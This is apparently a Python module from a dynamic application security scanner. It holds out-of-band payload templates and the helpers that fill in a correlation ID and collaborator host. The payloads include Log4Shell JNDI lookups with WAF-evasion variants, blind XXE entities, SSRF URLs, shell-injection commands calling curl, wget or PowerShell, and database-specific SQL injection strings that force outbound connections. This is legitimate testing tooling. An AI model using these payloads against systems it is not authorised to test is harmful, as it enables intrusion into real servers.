"""OOB payload templates.

Each template embeds a correlation ID and the collaborator's
hostname. They are instantiated *at injection time*, not
preselected, because the correlation ID is unique per injection.

Do **not** merge these templates into
``dast/injectors/payloads.py``. That file holds static,
correlation-free payloads used by the in-band confirmation path.
Adding a second templating mode there makes ``build_payload_set``
into two unrelated functions.

Template rendering
------------------
Templates are rendered with ``str.replace``, not ``str.format``.

``str.format`` parses every ``{`` in the template as the start
of a format field. Several Log4Shell templates contain Log4j's
own case-perturbation syntax ``${${lower:j}ndi:...}``, where the
``{${`` sequence is not a format field — it is literal payload
text. ``.format`` raises ``ValueError: unexpected '{' in field
name`` on the first such template.

``str.replace`` treats the template as plain text and only
substitutes the three fixed placeholder strings ``{id}``,
``{domain}``, ``{hex_id}``. The literal braces in the payload
survive intact, and the crash cannot happen.

Every template in this module produces a payload that either:

  * forces the target to make a DNS query for ``<id>.<domain>``,
  * forces the target to make an HTTP/HTTPS request to
    ``http(s)://<id>.<domain>/``,
  * forces the target to open an LDAP or SMTP connection.

Any one of those, when observed at the collaborator, is
definitive proof of server-side execution.
"""
from __future__ import annotations

import logging
from typing import Dict, List, Optional

logger = logging.getLogger(__name__)


# ====================================================================
# Template registry
# ====================================================================
# Every template takes two format arguments: ``{id}`` (the
# correlation ID) and ``{domain}`` (the collaborator's hostname).
# Some payloads additionally take ``{hex_id}`` for encodings that
# strip dots (e.g. Log4j lookups that reject them).
_TEMPLATES: Dict[str, List[str]] = {

    # ----------------------------------------------------------------
    # Log4Shell — the canonical use case. Every payload here is a
    # JNDI lookup. The LDAP protocol is the one most commonly
    # resolvable; the others are fallbacks for hardened targets
    # that block outbound LDAP but allow HTTP.
    # ----------------------------------------------------------------
    "log4shell": [
        "${jndi:ldap://{id}.{domain}/a}",
        "${jndi:ldaps://{id}.{domain}/a}",
        "${jndi:http://{id}.{domain}/a}",
        "${jndi:dns://{id}.{domain}/a}",
        # Case-perturbed variant. Log4j normalises lower-case, but
        # some WAFs match the exact token "jndi:" and miss these.
        "${${lower:j}ndi:ldap://{id}.{domain}/a}",
        "${${upper:j}ndi:ldap://{id}.{domain}/a}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://{id}.{domain}/a}",
        # Base64-encoded class name variant — triggers Log4j's
        # class-name lookup on the collaborator's JNDI server.
        "${jndi:ldap://{id}.{domain}/Basic/Command/Base64/aWQ=}",
    ],

    # ----------------------------------------------------------------
    # Blind XXE — three delivery shapes.
    # ----------------------------------------------------------------
    "blind_xxe": [
        # External entity pointing at HTTP.
        '<?xml version="1.0"?>'
        '<!DOCTYPE root [<!ENTITY x SYSTEM '
        '"http://{id}.{domain}/x">]><root>&x;</root>',

        # External entity pointing at DNS. Fires even when HTTP
        # egress is blocked but DNS resolution is permitted.
        '<?xml version="1.0"?>'
        '<!DOCTYPE root [<!ENTITY x SYSTEM '
        '"dns://{id}.{domain}/x">]><root>&x;</root>',

        # Parameter entity — fires during DTD parsing before
        # element content is even read.
        '<?xml version="1.0"?>'
        '<!DOCTYPE root [<!ENTITY % x SYSTEM '
        '"http://{id}.{domain}/x"> %x;]><root/>',
    ],

    # ----------------------------------------------------------------
    # Blind SSRF — target fetches the URL.
    # ----------------------------------------------------------------
    "blind_ssrf": [
        "http://{id}.{domain}/",
        "https://{id}.{domain}/",
        "http://{id}.{domain}:80/",
        "https://{id}.{domain}:443/",
        # Protocol-relative.
        "//{id}.{domain}/",
        # DNS-only (no protocol prefix). Works when the target
        # resolves user input as a hostname without validating
        # scheme.
        "{id}.{domain}",
    ],

    # ----------------------------------------------------------------
    # Blind RCE — command that reaches out.
    # ----------------------------------------------------------------
    "blind_rce": [
        # Linux — most shells.
        "; curl -s http://{id}.{domain}/",
        "; wget -qO- http://{id}.{domain}/",
        "| curl -s http://{id}.{domain}/",
        "`curl -s http://{id}.{domain}/`",
        "$(curl -s http://{id}.{domain}/)",
        "; nslookup {id}.{domain}",
        # Windows — cmd.exe.
        "& curl http://{id}.{domain}/",
        "& nslookup {id}.{domain}",
        "& powershell -c \"iwr http://{id}.{domain}/\"",
        # No-curl fallbacks for minimal containers.
        "; ping -c 1 {id}.{domain}",
        "& ping -n 1 {id}.{domain}",
    ],

    # ----------------------------------------------------------------
    # Blind SQLi — DB-specific outbound mechanisms. Each requires
    # a specific DB engine. The finding's evidence field must
    # record which DB was fingerprinted so the operator can
    # distinguish.
    # ----------------------------------------------------------------
    "blind_sqli": [
        # MSSQL — xp_dirtree / xp_fileexist trigger an SMB connection,
        # which resolves via DNS. Also works through sqlmap-style
        # stacked queries and the shorter OPENROWSET form.
        "'; EXEC master..xp_dirtree '\\\\{id}.{domain}\\a'; --",
        "' AND 1=0; EXEC master..xp_dirtree "
        "'\\\\{id}.{domain}\\a'; --",
        "'; EXEC master..xp_fileexist '\\\\{id}.{domain}\\a'; --",
        "1'; EXEC xp_dirtree '\\\\{id}.{domain}\\a'; --",
        # Oracle — UTL_HTTP / UTL_INADDR make outbound requests. The
        # DBMS_PIPE variant works where direct network packages are
        # restricted but a scheduler job is allowed.
        "' AND UTL_HTTP.REQUEST('http://{id}.{domain}/')=1--",
        "' AND UTL_INADDR.GET_HOST_ADDRESS('{id}.{domain}')=1--",
        "'||UTL_HTTP.REQUEST('http://{id}.{domain}/')||'--",
        # PostgreSQL — COPY TO PROGRAM needs superuser, but the
        # dblink / pg_read_file variants cover more deployments.
        "'; COPY (SELECT '') TO PROGRAM "
        "'curl http://{id}.{domain}/';--",
        "'; COPY (SELECT '') TO PROGRAM "
        "'wget -qO- http://{id}.{domain}/';--",
        "' AND (SELECT * FROM dblink('host={id}.{domain} "
        "user=x password=x dbname=x','SELECT 1') AS t(a int))IS NOT NULL--",
        # MySQL / MariaDB — UNC LOAD_FILE is Windows-only; the other
        # variants use LOCAL INFILE (client-side) and the sys_exec /
        # sys_eval UDF when present. These are the realistic OOB paths
        # on a Linux MySQL target.
        "' AND LOAD_FILE('\\\\\\\\{id}.{domain}\\\\a')--",
        "' AND LOAD_FILE(CONCAT('\\\\\\\\', '{id}.{domain}',"
        "'\\\\a'))--",
        "'; LOAD DATA LOCAL INFILE '\\\\\\\\{id}.{domain}\\\\a' "
        "INTO TABLE fusen_probe--",
        "'; SELECT sys_exec(''curl http://{id}.{domain}/'');--",
        "'; SELECT sys_eval(''wget -qO- http://{id}.{domain}/'');--",
    ],
}


# ====================================================================
# Template rendering
# ====================================================================
def _render_template(
    template: str, correlation_id: str, oob_host: str,
) -> str:
    """Substitute placeholders without parsing ``{``.

    ``.format()`` fails on templates containing literal
    ``${${...`` sequences because ``{${`` is parsed as a nested
    format field and raises ``ValueError: unexpected '{' in field
    name``. ``replace`` is safe because the placeholder names are
    fixed strings that cannot appear by accident inside a Log4j
    case-perturbation expression.
    """
    out = template.replace("{id}", correlation_id)
    out = out.replace("{domain}", oob_host)
    out = out.replace("{hex_id}", correlation_id.replace("-", ""))
    return out


# ====================================================================
# Public API
# ====================================================================
def build_oob_payload(
    vuln_class: str,
    correlation_id: str,
    oob_host: str,
    variant_index: int = 0,
) -> Optional[str]:
    """Build one OOB payload for the given class.

    ``variant_index`` cycles through the class's templates so a
    scan can try multiple delivery mechanisms against the same
    parameter. Returns ``None`` if the vuln class is unknown or
    has no OOB template.
    """
    templates = _TEMPLATES.get(vuln_class.lower())
    if not templates:
        return None
    if variant_index < 0 or variant_index >= len(templates):
        variant_index = 0
    return _render_template(
        templates[variant_index], correlation_id, oob_host,
    )


def all_payloads_for_class(
    vuln_class: str,
    correlation_id: str,
    oob_host: str,
) -> List[str]:
    """Return every template instantiated for a class.

    Callers iterate this when they want to try all variants
    against one parameter in a single pass (e.g. Log4Shell in
    every header).
    """
    templates = _TEMPLATES.get(vuln_class.lower(), [])
    return [
        _render_template(t, correlation_id, oob_host)
        for t in templates
    ]


def supports_oob(vuln_class: str) -> bool:
    """Return True if this class has any OOB payload template."""
    return vuln_class.lower() in _TEMPLATES